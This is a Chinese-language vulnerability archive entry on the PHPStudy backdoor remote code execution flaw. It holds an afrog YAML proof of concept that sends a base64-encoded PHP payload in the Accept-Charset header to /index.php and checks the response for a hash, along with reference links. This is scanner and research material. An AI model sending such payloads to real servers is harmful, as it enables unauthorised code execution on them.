---
title: 'phpstudy-backdoor-rce: Phpstudy backdoor rce'
cve: ''
severity: 高危
type: ''
vendor: ''
product: phpstudy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpstudy-backdoor-rce.yaml
biupoc_url: https://poc.biu.life/ti/Phps6y3t5iHPCiAlUNtzghPAH192huJuJDIpn6NZUlh8P5-0LGHromE8R3ohxMcjuUiU-9sfag
references:
- https://github.com/theLSA/phpstudy-backdoor-rce
- https://github.com/theLSA/phpstudy-backdoor-rce/blob/master/phpstudy-backdoor-rce.py
- https://www.exploit-db.com/exploits/48192
- https://www.rapid7.com/db/modules/exploit/multi/http/phpstudy_backdoor_rce/
- https://github.com/ajisai-babu/phpstudy-backdoor-rce
- https://vulncheck.com/advisories/php-study-backdoor-rce
- https://www.sentinelone.com/vulnerability-database/cve-2025-34061/
- https://github.com/xzajyjs/phpstudy_Backdoor-EXP
- https://saferoad.cc/Sectool/PHPstudy-backdoor-RCE-tool.html
- https://github.com/advisories/GHSA-2mv3-3vpm-p5pm
---

# phpstudy-backdoor-rce: Phpstudy backdoor rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Phps6y3t5iHPCiAlUNtzghPAH192huJuJDIpn6NZUlh8P5-0LGHromE8R3ohxMcjuUiU-9sfag) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpstudy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Phpstudy backdoor rce vulnerability

## PoC

```yaml
id: phpstudy-backdoor-rce

info:
  name: Phpstudy backdoor rce
  author: 17bdw
  severity: critical
  description: |-
    Phpstudy backdoor rce vulnerability
  tags: phpstudy,rce
  created: 2023/10/13

set:
  r: randomLowercase(6)
  payload: base64("printf(md5('" + r + "'));")
rules:
  r0:
    request:
      method: GET
      path: /index.php
      headers:
        Accept-Charset: "{{payload}}"
        Accept-Encoding: gzip,deflate
    expression: response.body.bcontains(bytes(md5(r)))
expression: r0()
```

独立文件：[`pocs/2025/2025_phpstudy-backdoor-rce-phpstudy-backdoor-rce.yaml`](../../pocs/2025/2025_phpstudy-backdoor-rce-phpstudy-backdoor-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpstudy-backdoor-rce.yaml
- https://github.com/theLSA/phpstudy-backdoor-rce
- https://github.com/theLSA/phpstudy-backdoor-rce/blob/master/phpstudy-backdoor-rce.py
- https://www.exploit-db.com/exploits/48192
- https://www.rapid7.com/db/modules/exploit/multi/http/phpstudy_backdoor_rce/
- https://github.com/ajisai-babu/phpstudy-backdoor-rce
- https://vulncheck.com/advisories/php-study-backdoor-rce
- https://www.sentinelone.com/vulnerability-database/cve-2025-34061/
- https://github.com/xzajyjs/phpstudy_Backdoor-EXP
- https://saferoad.cc/Sectool/PHPstudy-backdoor-RCE-tool.html
- https://github.com/advisories/GHSA-2mv3-3vpm-p5pm
